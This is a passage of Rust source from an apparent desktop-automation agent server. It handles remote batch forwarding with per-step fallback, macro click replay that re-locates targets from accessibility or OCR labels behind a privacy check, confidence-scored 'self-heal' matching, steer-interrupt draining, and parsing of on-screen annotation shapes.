        return Err(SubBatchUnpackError::Fallback(text.to_string()));
    }
    if let Ok(payload) = serde_json::from_str::<SubBatchPayload>(text) {
        if payload.__wmcp_subbatch == 1 && payload.steps.len() == expected_len {
            let mut ordered: Vec<Option<SubBatchStepResult>> = vec![None; expected_len];
            let mut valid = true;
            for mut r in payload.steps {
                if r.index >= expected_len || ordered[r.index].is_some() {
                    valid = false;
                    break;
                }
                r.preview = format_remote_preview(&r.preview, node_name, max_chars);
                let idx = r.index;
                ordered[idx] = Some(r);
            }
            if valid && ordered.iter().all(|s| s.is_some()) {
                return Ok(ordered.into_iter().map(|s| s.unwrap()).collect());
            }
        }
    }
    if let Some(parsed) = parse_legacy_subbatch_text(text, expected_len, node_name, max_chars) {
        return Ok(parsed);
    }
    Err(SubBatchUnpackError::Fallback(
        "remote spoke did not return a valid sub-batch payload".into(),
    ))
}

async fn execute_remote_subbatch_group(
    st: Arc<AppState>,
    hub: Arc<crate::hub::Hub>,
    node: crate::hub::Node,
    metas: Vec<SubBatchStepMeta>,
    substeps: Vec<Value>,
    wtag: usize,
    max_chars: usize,
    batch_auto_heal: bool,
    task_id: Option<String>,
) -> Vec<BatchStepOutcome> {
    let expected_len = metas.len();
    let sub_args = build_remote_subbatch_args(substeps, max_chars);
    let t0 = Instant::now();
    let resp = hub.forward(&node, "Batch", sub_args).await;
    let wall_ms = t0.elapsed().as_millis() as u64;

    match unpack_subbatch_response(&resp, expected_len, &node.name, max_chars) {
        Ok(unpacked) => {
            let mut outcomes = Vec::with_capacity(expected_len);
            for (meta, res) in metas.into_iter().zip(unpacked.into_iter()) {
                let mut preview = res.preview;
                if res.attempts > 1 && res.err.is_none() && !preview.contains("[recovered after ") {
                    preview = format!("{preview} [recovered after {} retries]", res.attempts - 1);
                }
                if res.err.is_none() {
                    if let Some(ref ik) = meta.idem_key {
                        let _ = durable::record_idempotency_async(
                            st.cfg.dir.clone(),
                            ik.clone(),
                            task_id.clone(),
                            meta.tool.clone(),
                            preview.clone(),
                        )
                        .await;
                    }
                }
                outcomes.push(BatchStepOutcome {
                    idx: meta.orig_idx,
                    wtag,
                    tool: meta.tool,
                    save_as: meta.save_as,
                    idem_key: meta.idem_key,
                    ms: res.ms,
                    attempts: res.attempts,
                    step_err: if res.ok { None } else { res.err.or_else(|| Some(preview.clone())) },
                    preview,
                    raw_text: res.raw,
                });
            }
            outcomes
        }
        Err(SubBatchUnpackError::HardError(err_msg)) => {
            metas
                .into_iter()
                .map(|meta| BatchStepOutcome {
                    idx: meta.orig_idx,
                    wtag,
                    tool: meta.tool,
                    save_as: meta.save_as,
                    idem_key: meta.idem_key,
                    ms: wall_ms,
                    attempts: 1,
                    step_err: Some(err_msg.clone()),
                    preview: err_msg.clone(),
                    raw_text: String::new(),
                })
                .collect()
        }
        Err(SubBatchUnpackError::Fallback(_)) => {
            // Graceful fallback: execute each step individually via standard hub dispatch
            let mut set = tokio::task::JoinSet::new();
            let mut outcomes: Vec<Option<BatchStepOutcome>> = (0..expected_len).map(|_| None).collect();
            for (local_pos, meta) in metas.into_iter().enumerate() {
                let st_c = st.clone();
                let tid_c = task_id.clone();
                crate::client::spawn(&mut set,async move {
                    let (dt, attempts, step_err, mut preview, raw_text) = execute_step_with_retries(
                        &st_c,
                        &meta.tool,
                        meta.step_args,
                        &meta.step_raw,
                        max_chars,
                        batch_auto_heal,
                    )
                    .await;
                    if attempts > 1 && step_err.is_none() {
                        preview = format!("{preview} [recovered after {} retries]", attempts - 1);
                    }
                    if step_err.is_none() {
                        if let Some(ref ik) = meta.idem_key {
                            let _ = durable::record_idempotency_async(
                                st_c.cfg.dir.clone(),
                                ik.clone(),
                                tid_c,
                                meta.tool.clone(),
                                preview.clone(),
                            )
                            .await;
                        }
                    }
                    (
                        local_pos,
                        BatchStepOutcome {
                            idx: meta.orig_idx,
                            wtag,
                            tool: meta.tool,
                            save_as: meta.save_as,
                            idem_key: meta.idem_key,
                            ms: dt,
                            attempts,
                            step_err,
                            preview,
                            raw_text,
                        },
                    )
                });
            }
            while let Some(joined) = set.join_next().await {
                if let Ok((local_pos, outcome)) = joined {
                    outcomes[local_pos] = Some(outcome);
                }
            }
            outcomes.into_iter().flatten().collect()
        }
    }
}

/// `[W20-03]` Self-healing semantic macro replay: verifies/focuses `expected_app` (with `PrivacyGuard`
/// re-check) and rebinds `Click` coordinates from live AX/UIA/OCR `target_ref` before falling back to
/// recorded `[cx, cy]`.
/// `[W22-02]` Pure cross-OS label-snapshot matcher for `#id`, `uia:<name>`, `ocr:<name>`, or plain name.
pub(crate) fn resolve_macro_target_ref_in_label_pairs(
    labels: &[(String, (i32, i32))],
    target_ref: &str,
) -> Option<[i32; 2]> {
    let tref = target_ref.trim();
    if tref.is_empty() || tref == "explicit" {
        return None;
    }
    if let Some(num_str) = tref.strip_prefix('#') {
        if let Ok(id) = num_str.parse::<usize>() {
            if let Some((_, pt)) = labels.get(id) {
                return Some([pt.0, pt.1]);
            }
        }
    }
    let name_q = tref
        .strip_prefix("ax:")
        .or_else(|| tref.strip_prefix("AX:"))
        .or_else(|| tref.strip_prefix("uia:"))
        .or_else(|| tref.strip_prefix("UIA:"))
        .or_else(|| tref.strip_prefix("ocr:"))
        .or_else(|| tref.strip_prefix("OCR:"))
        .unwrap_or(tref)
        .trim();
    if !name_q.is_empty() {
        if let Some((_, pt)) = labels
            .iter()
            .find(|(name, _)| name.trim().eq_ignore_ascii_case(name_q))
        {
            return Some([pt.0, pt.1]);
        }
    }
    None
}

pub(crate) const LABEL_REBIND_MAX_AGE_MS: u64 = 15_000;

pub(crate) fn resolve_macro_click_target_ref_mac_or_cross(
    st: &AppState,
    target_ref: &str,
) -> Option<[i32; 2]> {
    let tref = target_ref.trim();
    if tref.is_empty() || tref == "explicit" {
        return None;
    }
    #[cfg(target_os = "macos")]
    {
        if let Some(((cx, cy), _)) = crate::mac::look::resolve_visual_label(tref) {
            return Some([cx, cy]);
        }
        // `[W22-01]` Strictly use TTL-enforced `find_cached_ocr_box_by_text` (no stale fallback)
        if let Some(q) = tref.strip_prefix("ocr:").or_else(|| tref.strip_prefix("OCR:")) {
            if let Some((_, [x, y, w, h])) = crate::mac::look::find_cached_ocr_box_by_text(q) {
                return Some([x + w / 2, y + h / 2]);
            }
        }
    }
    // `[W22-02]` / `[W24-01]` Cross-OS (macOS, Windows, Linux) live label-snapshot rebinding with 15s freshness TTL
    let (labels, age) = st.worker.labels_snapshot_with_age();
    if age > std::time::Duration::from_millis(LABEL_REBIND_MAX_AGE_MS) {
        return None;
    }
    if let Some(num_str) = tref.strip_prefix('#') {
        if let Ok(id) = num_str.parse::<usize>() {
            if let Some(lbl) = labels.get(id) {
                return Some([lbl.pt.0, lbl.pt.1]);
            }
        }
    }
    let name_q = tref
        .strip_prefix("ax:")
        .or_else(|| tref.strip_prefix("AX:"))
        .or_else(|| tref.strip_prefix("uia:"))
        .or_else(|| tref.strip_prefix("UIA:"))
        .or_else(|| tref.strip_prefix("ocr:"))
        .or_else(|| tref.strip_prefix("OCR:"))
        .unwrap_or(tref)
        .trim();
    if !name_q.is_empty() {
        if let Some(lbl) = labels
            .iter()
            .find(|l| l.name.trim().eq_ignore_ascii_case(name_q))
        {
            return Some([lbl.pt.0, lbl.pt.1]);
        }
    }
    None
}

/// `[W22-01]` Prepares macro Click args with unconditional `PrivacyGuard` check, `expected_app`
/// focusing, and fail-closed `on_drift: "abort"` or explicit `[rebind:hit]`/`[rebind:stale_fallback]` status.
pub(crate) fn prepare_macro_step_args_with_status(
    st: &AppState,
    step: &crate::macro_runner::MacroStep,
) -> Result<(Value, Option<&'static str>), String> {
    let mut args = step.args.clone();
    // `[W24-01]` Gate ALL macro steps (Click, Type, Shortcut, MultiEdit, Scroll, Drag, etc.) on PrivacyGuard.
    if crate::privacy::global().check_frontmost_sensitive().is_some() {
        return Err(format!(
            "Macro {} blocked by PrivacyGuard on sensitive frontmost app",
            step.tool
        ));
    }
    // `[W26-01]` Verify and focus `expected_app` for ALL macro steps (Type, Shortcut, MultiEdit, Scroll, Drag, Click).
    if let Some(exp) = step.expected_app.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        crate::voice_intent::focus_app_by_name_and_verify(exp)?;
    }
    if !step.tool.eq_ignore_ascii_case("Click") {
        return Ok((args, None));
    }
    let mut rebind_status: Option<&'static str> = None;
    if let Some(tref) = step
        .target_ref
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty() && *s != "explicit")
    {
        if let Some([cx, cy]) = resolve_macro_click_target_ref_mac_or_cross(st, tref) {
            if let Some(obj) = args.as_object_mut() {
                obj.insert("loc".into(), serde_json::json!([cx, cy]));
            }
            rebind_status = Some("[rebind:hit]");
        } else if step
            .on_drift
            .as_deref()
            .map(|s| s.trim().eq_ignore_ascii_case("abort"))
            .unwrap_or(false)
        {
            return Err(format!(
                "Macro Click target_ref '{tref}' failed to rebind (on_drift=abort)"
            ));
        } else {
            rebind_status = Some("[rebind:stale_fallback]");
        }
    }
    Ok((args, rebind_status))
}

/// `[W34-03]` Minimum normalized token-overlap confidence required before `self_heal` auto-clicks or persists.
pub(crate) const MIN_SELF_HEAL_CONFIDENCE: f64 = 0.60;

/// `[W36-01]` Strict token matcher: exact equality OR prefix-only match when `short.len() >= 4`
/// and `short.len() >= 75%` of `long.len()`, rejecting negation/mutation prefixes (`un-`, `non-`, `dis-`, `re-`).
fn self_heal_tokens_match(a: &str, b: &str) -> bool {
    if a == b {
        return true;
    }
    let (short, long) = if a.len() <= b.len() { (a, b) } else { (b, a) };
    if short.len() < 4 || short.len() * 100 < long.len() * 75 {
        return false;
    }
    // Reject negation/mutation prefixes that flip meaning (e.g. save vs unsave, connect vs disconnect).
    for neg in ["un", "non", "dis", "re"] {
        if long.starts_with(neg) && !short.starts_with(neg) {
            return false;
        }
    }
    long.starts_with(short)
}

/// `[W34-03]` / `[W36-01]` Computes normalized token-overlap confidence in `[0.0, 1.0]` with strict prefix rules.
pub(crate) fn compute_self_heal_confidence(query_low: &str, candidate_low: &str) -> f64 {
    let q = query_low.trim();
    let c = candidate_low.trim();
    if q.is_empty() || c.is_empty() {
        return 0.0;
    }
    if q == c {
        return 1.0;
    }
    let q_tokens: Vec<&str> = q
        .split(|ch: char| !ch.is_alphanumeric())
        .filter(|t| t.len() >= 2)
        .collect();
    let c_tokens: Vec<&str> = c
        .split(|ch: char| !ch.is_alphanumeric())
        .filter(|t| t.len() >= 2)
        .collect();
    if q_tokens.is_empty() || c_tokens.is_empty() {
        return if self_heal_tokens_match(q, c) { 0.70 } else { 0.0 };
    }
    let q_hits = q_tokens
        .iter()
        .filter(|qt| c_tokens.iter().any(|ct| self_heal_tokens_match(qt, ct)))
        .count();
    let c_hits = c_tokens
        .iter()
        .filter(|ct| q_tokens.iter().any(|qt| self_heal_tokens_match(qt, ct)))
        .count();
    if q_hits == 0 {
        return 0.0;
    }
    let dice = (q_hits + c_hits) as f64 / (q_tokens.len() + c_tokens.len()) as f64;
    let prefix_bonus = if (c.starts_with(q) || q.starts_with(c)) && q.len() >= 4 { 0.15 } else { 0.0 };
    (dice + prefix_bonus).clamp(0.0, 1.0)
}

/// `[W32-03]` / `[W34-01]` / `[W34-03]` Confidence-gated self-healing fallback cascade for deterministic macro replay:
/// 1) Live AX/UIA fuzzy token match against fresh `worker.labels_snapshot_with_age()` (15s TTL, confidence >= 0.60)
/// 2) Local cached OCR text match (macOS `find_cached_ocr_box_by_text`)
/// 3) Opt-in `VisionRing` recent dirty-ROI center anchor (`allow_roi_fallback == true`, never persisted)
pub(crate) fn self_heal_macro_click_target_opts(
    st: &AppState,
    raw_ref: &str,
    allow_roi_fallback: bool,
) -> Option<([i32; 2], String)> {
    let query = raw_ref
        .trim()
        .strip_prefix("ax:")
        .or_else(|| raw_ref.trim().strip_prefix("AX:"))
        .or_else(|| raw_ref.trim().strip_prefix("uia:"))
        .or_else(|| raw_ref.trim().strip_prefix("UIA:"))
        .or_else(|| raw_ref.trim().strip_prefix("ocr:"))
        .or_else(|| raw_ref.trim().strip_prefix("OCR:"))
        .or_else(|| raw_ref.trim().strip_prefix('#'))
        .unwrap_or(raw_ref.trim())
        .trim()
        .to_ascii_lowercase();
    if query.is_empty() {
        return None;
    }
    // Stage 1: Freshness-checked (15s TTL) & confidence-gated (>= 0.60) AX/UIA label match
    let (labels, age) = st.worker.labels_snapshot_with_age();
    if age <= std::time::Duration::from_millis(LABEL_REBIND_MAX_AGE_MS) {
        let mut best: Option<(f64, bool, [i32; 2], String)> = None;
        for lbl in labels.iter() {
            // Scrolled out of sight or gone: there is no point to hand out.
            #[cfg(target_os = "macos")]
            if lbl.pt == crate::mac::ax::NOWHERE {
                continue;
            }
            let name_low = lbl.name.trim().to_ascii_lowercase();
            let conf = compute_self_heal_confidence(&query, &name_low);
            if conf >= MIN_SELF_HEAL_CONFIDENCE {
                let is_exact_or_prefix = name_low == query || name_low.starts_with(&query);
                let pt = [lbl.pt.0, lbl.pt.1];
                let better = match &best {
                    None => true,
                    Some((b_conf, b_pref, _, _)) => {
                        conf > *b_conf + 1e-6 || ((conf - *b_conf).abs() <= 1e-6 && is_exact_or_prefix && !*b_pref)
                    }
                };
                if better {
                    best = Some((conf, is_exact_or_prefix, pt, format!("ax:{}", lbl.name.trim())));
                }
            }
        }
        if let Some((_, _, pt, new_ref)) = best {
            return Some((pt, new_ref));
        }
    }
    // Stage 2: TTL-enforced (15s) & confidence-gated (>= 0.60) local cached OCR box match
    #[cfg(target_os = "macos")]
    {
        if let Some((ocr_txt, [rx, ry, rw, rh])) = crate::mac::look::find_cached_ocr_box_by_text(&query) {
            if compute_self_heal_confidence(&query, &ocr_txt.to_ascii_lowercase()) >= MIN_SELF_HEAL_CONFIDENCE {
                return Some(([rx + rw / 2, ry + rh / 2], format!("ocr:{query}")));
            }
        }
    }
    // Stage 3: Opt-in VisionRing recent dirty-ROI center anchor (never auto-enabled, never persisted)
    if allow_roi_fallback {
        let ring = crate::vision_ring::global_ring();
        if let Some(meta) = ring.latest_meta() {
            if let Some(ref d) = meta.diff_from_prev {
                if d.dirty_tiles > 0 && d.dirty_tiles <= 64 {
                    if let Some([bx, by, bw, bh]) = crate::vision_ring::tile_mask_bbox_scaled(
                        &d.tile_mask,
                        meta.width,
                        meta.height,
                        meta.origin_x,
                        meta.origin_y,
                        meta.scale,
                    ) {
                        return Some(([bx + bw / 2, by + bh / 2], format!("roi:{bx},{by},{bw},{bh}")));
                    }
                }
            }
        }
    }
    None
}

pub(crate) fn self_heal_macro_click_target(
    st: &AppState,
    raw_ref: &str,
) -> Option<([i32; 2], String)> {
    self_heal_macro_click_target_opts(st, raw_ref, false)
}

pub(crate) fn prepare_macro_step_args_self_heal_opts(
    st: &AppState,
    step: &crate::macro_runner::MacroStep,
    self_heal: bool,
    allow_roi_fallback: bool,
) -> Result<(Value, Option<&'static str>, Option<String>), String> {
    if !self_heal {
        let (args, tag) = prepare_macro_step_args_with_status(st, step)?;
        return Ok((args, tag, None));
    }
    let mut args = step.args.clone();
    if let Some(sensitive_app) = crate::privacy::global().check_frontmost_sensitive() {
        return Err(crate::privacy::PrivacyGuard::redact_message(
            &sensitive_app,
            "macro execution",
        ));
    }
    if let Some(exp) = step.expected_app.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        crate::voice_intent::focus_app_by_name_and_verify(exp)?;
    }
    if !step.tool.eq_ignore_ascii_case("Click") {
        return Ok((args, None, None));
    }
    if let Some(tref) = step
        .target_ref
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty() && *s != "explicit")
    {
        if let Some([cx, cy]) = resolve_macro_click_target_ref_mac_or_cross(st, tref) {
            if let Some(obj) = args.as_object_mut() {
                obj.insert("loc".into(), serde_json::json!([cx, cy]));
            }
            return Ok((args, Some("[rebind:hit]"), None));
        }
        if let Some(([hx, hy], healed_ref)) = self_heal_macro_click_target_opts(st, tref, allow_roi_fallback) {
            if let Some(obj) = args.as_object_mut() {
                obj.insert("loc".into(), serde_json::json!([hx, hy]));
            }
            return Ok((args, Some("[self_heal:hit]"), Some(healed_ref)));
        }
        if step
            .on_drift
            .as_deref()
            .map(|s| s.trim().eq_ignore_ascii_case("abort"))
            .unwrap_or(false)
        {
            return Err(format!(
                "Macro Click target_ref '{tref}' failed to rebind or self-heal (on_drift=abort)"
            ));
        }
        return Ok((args, Some("[rebind:stale_fallback]"), None));
    }
    Ok((args, None, None))
}

#[allow(dead_code)]
pub(crate) fn prepare_macro_step_args_self_heal(
    st: &AppState,
    step: &crate::macro_runner::MacroStep,
    self_heal: bool,
) -> Result<(Value, Option<&'static str>, Option<String>), String> {
    prepare_macro_step_args_self_heal_opts(st, step, self_heal, false)
}

#[allow(dead_code)]
pub(crate) fn prepare_macro_step_args(
    st: &AppState,
    step: &crate::macro_runner::MacroStep,
) -> Result<Value, String> {
    prepare_macro_step_args_with_status(st, step).map(|(args, _)| args)
}

/// `[W20-02]` Deduplicated 250ms steer-drain + `failed_in_drain` + `aborted_in_flight` + checkpoint
/// handler shared by both auto-DAG and parallel-DAG execution loops.
#[allow(clippy::too_many_arguments)]
async fn drain_dag_on_steer(
    control: &crate::control::AgentControl,
    pending_steers: &[crate::control::SteerDirective],
    join_set: &mut tokio::task::JoinSet<Vec<BatchStepOutcome>>,
    sched: &mut FairDagScheduler,
    lines: &mut [String],
    completed: &mut usize,
    total_steps: usize,
    include_worker_tag: bool,
    checkpoint: &mut Option<TaskCheckpoint>,
    cp_writer: &Option<AsyncCheckpointWriter>,
) -> String {
    let combined = pending_steers
        .iter()
        .map(|d| d.text.as_str())
        .collect::<Vec<_>>()
        .join("; ");
    let deadline = tokio::time::Instant::now() + Duration::from_millis(250);
    let mut failed_in_drain = 0usize;
    while !join_set.is_empty() {
        match tokio::time::timeout_at(deadline, join_set.join_next()).await {
            Ok(Some(Ok(outcomes))) => {
                for out in outcomes {
                    sched.mark_completed(out.idx);
                    if let Some(ref err) = out.step_err {
                        failed_in_drain += 1;
                        lines[out.idx] = if include_worker_tag {
                            format!("[{} w{}] FAIL {} ({}ms): {err}", out.idx + 1, out.wtag, out.tool, out.ms)
                        } else {
                            format!("[{}] FAIL {} ({}ms): {err}", out.idx + 1, out.tool, out.ms)
                        };
                    } else {
                        *completed += 1;
                        lines[out.idx] = if include_worker_tag {
                            format!("[{} w{}] OK   {} ({}ms): {}", out.idx + 1, out.wtag, out.tool, out.ms, out.preview)
                        } else {
                            format!("[{}] OK   {} ({}ms): {}", out.idx + 1, out.tool, out.ms, out.preview)
                        };
                    }
                }
            }
            Ok(Some(Err(_))) => {
                failed_in_drain += 1;
            }
            _ => break,
        }
    }
    let aborted_steps = sched.in_flight_step_numbers();
    join_set.abort_all();
    let vseq = crate::vision_ring::global_ring()
        .latest_meta()
        .map(|m| m.seq)
        .unwrap_or(0);
    let summary = format!(
        "[STEER_INTERRUPT: \"{combined}\"] (halted parallel DAG with {}/{total_steps} completed, failed_in_drain={failed_in_drain}, aborted_in_flight={aborted_steps:?}, vision_seq={vseq})",
        *completed
    );
    if let Some(ref mut cp) = checkpoint {
        cp.completed_steps = *completed;
        cp.status = "steer_interrupted".into();
        cp.updated_at = durable::now_iso();
        if let Some(ref w) = cp_writer {
            w.enqueue(cp.clone());
        }
    }
    control.record(
        "Batch",
        format!("steer_drain({}/{total_steps})", *completed),
        "steer_interrupted",
        0,
        summary.clone(),
        failed_in_drain > 0,
    );
    summary
}

/// `[W24-03]` Parsed native on-screen annotation shape for `Batch(action="annotate")`.
#[derive(Clone, Debug, PartialEq)]
pub(crate) struct BatchAnnotationShape {
    pub kind: String,
    pub x: f64,
    pub y: f64,
    pub w: f64,
    pub h: f64,
    pub x2: f64,
    pub y2: f64,
    pub radius: f64,
    pub label: Option<String>,
    pub color: Option<String>,
    pub tag: String,
    pub ttl_ms: u64,
    /// `[W26-03]` Optional live element anchor (`#id` or `ocr:<query>`) resolved at dispatch time.
    pub target_ref: Option<String>,
    /// `[W28-02]` True when the caller explicitly supplied `x` or `y` coordinates.
    pub has_explicit_xy: bool,
    /// `small`, `medium`, `large` and the like, for words or a whole picture.
    pub size: Option<String>,
    /// The point the caller gave, which a drawing's own box would replace.
    pub asked_at: Option<(f64, f64)>,
    /// `[W28-03]` Translucent spotlight dimming backdrop with cutout around target.
    pub dim_background: bool,
    /// `[W28-03]` Live window-origin tracking for moving/resizing windows.
    pub anchor_track: bool,
    pub replace_tag: bool,
    /// `[W28-03]` Resolved window ID for live `anchor_track` updates.
    pub anchor_window_id: Option<u32>,
    /// `[W28-03]` Initial logical window origin `[x, y]` for `anchor_track` deltas.
    pub anchor_origin: Option<[i32; 2]>,
    /// The pen strokes of a `draw` shape, already reduced to what the display reads.
    pub strokes: Option<Value>,
}

pub(crate) fn parse_batch_annotation_shapes(a: &Value) -> Result<Vec<BatchAnnotationShape>, String> {
    let default_tag = a
        .get("tag")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("mcp_annotate");
    let asked = a.get("ttl_ms").and_then(|v| v.as_u64()).map(mark_lifetime);
    let raw_items: Vec<&Value> = if let Some(arr) = a.get("shapes").and_then(|v| v.as_array()) {
        if arr.is_empty() {
            return Err("Batch annotate requires a non-empty 'shapes' array".into());
        }
        arr.iter().take(32).collect()
    } else if a.get("kind").is_some() || a.get("shape").is_some() {
        vec![a]
    } else {
        return Err("Batch annotate requires 'shapes' array (or single shape with 'kind')".into());
    };

    // Marks drawn together are read together, a circle along with its note.
    let words: u64 = raw_items
        .iter()
        .filter_map(|i| i.get("label").or_else(|| i.get("text")).and_then(Value::as_str))
        .map(|s| s.trim().chars().count() as u64)
        .sum();

    let mut out = Vec::with_capacity(raw_items.len());
    for (idx, item) in raw_items.iter().enumerate() {
        // Models borrow `loc` from Click, and `type`, `r`, `from` and `to`
        // from drawing code. Read those too.
        let raw_kind = item
            .get("kind")
            .or_else(|| item.get("shape"))
            .or_else(|| item.get("type"))
            .and_then(|v| v.as_str())
            .unwrap_or("circle")
            .trim()
            .to_ascii_lowercase();
        let kind = match raw_kind.as_str() {
            "circle" | "rect" | "arrow" | "text" | "callout" | "draw" => raw_kind,
            other => {
                return Err(format!(
                    "Batch annotate shape[{idx}] unsupported kind '{other}' (expected draw|circle|rect|arrow|text|callout)"
                ));
            }
        };
        let num = |key: &str| item.get(key).and_then(Value::as_f64);
        let pair = |keys: &[&str]| {
            keys.iter().find_map(|key| {
                let at = item.get(*key)?.as_array()?;
                Some((at.first()?.as_f64()?, at.get(1)?.as_f64()?))
            })
        };
        let loc = pair(&["loc", "at", "center", "from"]);
        let tip = num("x2").zip(num("y2")).or_else(|| pair(&["to"]));
        let target_ref = item
            .get("target_ref")
            .and_then(|v| v.as_str())
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        // An arrow given only its tip gets a short tail up and to the left.
        let tail = tip.filter(|_| kind == "arrow").map(|(x, y)| (x - 64.0, y - 44.0));
        let asked_x = num("x").or(loc.map(|at| at.0));
        let asked_y = num("y").or(loc.map(|at| at.1));
        let has_explicit_xy = asked_x.is_some() || asked_y.is_some();
        // A mark with no place would be drawn in the top left corner. Say so
        // instead, and the caller sends the place.
        if matches!(kind.as_str(), "circle" | "rect" | "arrow") && !has_explicit_xy && tail.is_none() && target_ref.is_none() {
            return Err(format!("Batch annotate shape[{idx}] ({kind}) has no place: give x and y, or target_ref"));
        }
        let x = asked_x.or(tail.map(|at| at.0)).unwrap_or(0.0);
        let y = asked_y.or(tail.map(|at| at.1)).unwrap_or(0.0);
        // A callout given only a point has no box to outline.
        let (no_w, no_h) = if kind == "callout" { (0.0, 0.0) } else { (100.0, 40.0) };
        let w = item.get("w").and_then(|v| v.as_f64()).unwrap_or(no_w);
        let h = item.get("h").and_then(|v| v.as_f64()).unwrap_or(no_h);
        let x2 = tip.map_or(x + 80.0, |at| at.0);
        let y2 = tip.map_or(y, |at| at.1);
        let radius = num("radius")
            .or_else(|| num("r"))
            .unwrap_or_else(|| (w.min(h) * 0.5).clamp(12.0, 240.0));
        let label = item
            .get("label")
            .or_else(|| item.get("text"))
            .and_then(|v| v.as_str())
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        let color = item
            .get("color")
            .and_then(|v| v.as_str())
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty());
        let tag = item
            .get("tag")
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or(default_tag)
            .to_string();
        let drawing = if kind == "draw" { Some(crate::ink::strokes(item)?) } else { None };
        // A drawing is the thing that was asked for, so it stays until cleared.
        let stays = asked.unwrap_or_else(|| if drawing.is_some() { 600_000 } else { reading_time(words) });
        let ttl_ms = item.get("ttl_ms").and_then(|v| v.as_u64()).map_or(stays, mark_lifetime);
        let dim_background = item
            .get("dim_background")
            .or_else(|| a.get("dim_background"))
            .and_then(|v| v.as_bool())
            .unwrap_or(false);
        let anchor_track = item
            .get("anchor_track")
            .or_else(|| a.get("anchor_track"))
            .and_then(|v| v.as_bool())
            .unwrap_or(false);
        out.push(BatchAnnotationShape {
            kind,
            x,
            y,
            w,
            h,
            x2,
            y2,
            radius,
            label,
            color,
            tag,
            ttl_ms,
            target_ref,
            has_explicit_xy,
            size: item.get("size").and_then(Value::as_str).map(str::to_string),
            asked_at: asked_x.zip(asked_y),
            dim_background,
            anchor_track,
            replace_tag: item.get("replace_tag").or_else(|| a.get("replace_tag")).and_then(Value::as_bool).unwrap_or(false),
            anchor_window_id: None,
            anchor_origin: None,
            strokes: None,
        });
        if let (Some((strokes, [x, y, w, h])), Some(shape)) = (drawing, out.last_mut()) {
            (shape.x, shape.y, shape.w, shape.h) = (x, y, w, h);
            shape.has_explicit_xy = true;
            shape.strokes = Some(strokes);
        }
    }
    Ok(out)
}

#[cfg(target_os = "macos")]
fn mac_annotation(s: &BatchAnnotationShape) -> crate::mac::overlay::AnnotationSpec {
        crate::mac::overlay::AnnotationSpec {
            shape: s.kind.clone(),
            x: s.x,
            y: s.y,
            w: s.w,
            h: s.h,
            x2: s.x2,
            y2: s.y2,
            radius: s.radius,
            text: s.label.clone(),
            color: s.color.clone(),
            ttl_ms: Some(s.ttl_ms),
            tag: Some(s.tag.clone()),
            clear_tag: None,
            replace_tag: s.replace_tag,
            dim_background: s.dim_background,
            anchor_track: s.anchor_track,
            anchor_window_id: s.anchor_window_id,
            anchor_origin: s.anchor_origin,
        }
}

fn dispatch_single_annotation(st: &AppState, s: &BatchAnnotationShape) {
    #[cfg(target_os = "macos")]
    {
        let mut mark=mac_annotation(s);
        if mark.shape=="callout" && !crate::pilot::guides::desktop(){mark.shape="text".into();}
        st.overlay.notify_annotation(mark);
    }
    #[cfg(windows)]
    {
        let rgb = s
            .color
            .as_deref()
            .and_then(crate::overlay_draw::parse_hex_rgb)
            .unwrap_or((120, 238, 196));
        let lbl = s.label.clone().unwrap_or_default();
        let ann = match s.kind.as_str() {
            "rect" => crate::overlay_draw::OverlayAnnotation::Rect {
                x: s.x.round() as i32,
                y: s.y.round() as i32,
                w: s.w.round() as i32,
                h: s.h.round() as i32,
                color: rgb,
                label: lbl,
            },
            "arrow" => crate::overlay_draw::OverlayAnnotation::Arrow {
                x1: s.x.round() as i32,
                y1: s.y.round() as i32,
                x2: s.x2.round() as i32,
                y2: s.y2.round() as i32,
                color: rgb,
                label: lbl,
            },
            "text" | "callout" => crate::overlay_draw::OverlayAnnotation::Text {
                x: s.x.round() as i32,
                y: s.y.round() as i32,
                color: rgb,
                text: lbl,
            },
            _ => crate::overlay_draw::OverlayAnnotation::Circle {
                cx: s.x.round() as i32,
                cy: s.y.round() as i32,
                r: s.radius.round() as i32,
                color: rgb,
                label: lbl,
            },
        };
        st.overlay.add_tagged_annotation_full(
            &s.tag,
            ann,
            s.ttl_ms,
            s.dim_background,
            s.anchor_track,
            s.anchor_window_id,
            s.anchor_origin,
            s.replace_tag,
        );
    }
    #[cfg(not(any(target_os = "macos", windows)))]
    {
        let _ = (st, s);
    }
}

/// `[W26-03]` Resolves a `target_ref` (`#id`, `ax:<name>`, or `ocr:<query>`) to live element
/// bounding box `[x, y, w, h]` in logical screen coordinates.
/// `[W30-01]` Lightweight fingerprint of the current UI label cache so speculative prefetch
/// invalidates immediately if a snapshot/label refresh occurred before the next step runs.
/// `[W32-01]` Cross-OS monotonic UI label-cache generation counter incremented whenever
/// `Snapshot` or `Look` refreshes the label map on macOS, Windows, or Linux.
static LABELS_GENERATION: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);

pub(crate) fn bump_labels_generation() -> u64 {
    crate::client::CURRENT.try_with(|c|c.generation.fetch_add(1,std::sync::atomic::Ordering::AcqRel))
        .unwrap_or_else(|_|LABELS_GENERATION.fetch_add(1,std::sync::atomic::Ordering::AcqRel))+1
}

pub(crate) fn current_labels_generation() -> u64 {
    crate::client::CURRENT.try_with(|c|c.generation.load(std::sync::atomic::Ordering::Acquire))
        .unwrap_or_else(|_|LABELS_GENERATION.load(std::sync::atomic::Ordering::Acquire))
}

pub(crate) fn labels_generation_fingerprint(_st: &AppState) -> u64 {
    current_labels_generation()
}

/// `[W30-01]` Validates that a speculatively prefetched target rect is still fresh:
/// rejects if `labels` generation advanced or if `VisionRing` recorded any dirty tiles
/// overlapping `pf_rect` since `pf_ring_seq`.
pub(crate) fn is_prefetched_target_valid(
    ring: &crate::vision_ring::VisionRing,
    pf_ring_seq: u64,
    pf_rect: [i32; 4],
    pf_labels_gen: u64,
    cur_labels_gen: u64,
) -> bool {
    if pf_labels_gen != cur_labels_gen {
        return false;
    }
    if pf_ring_seq > 0 {
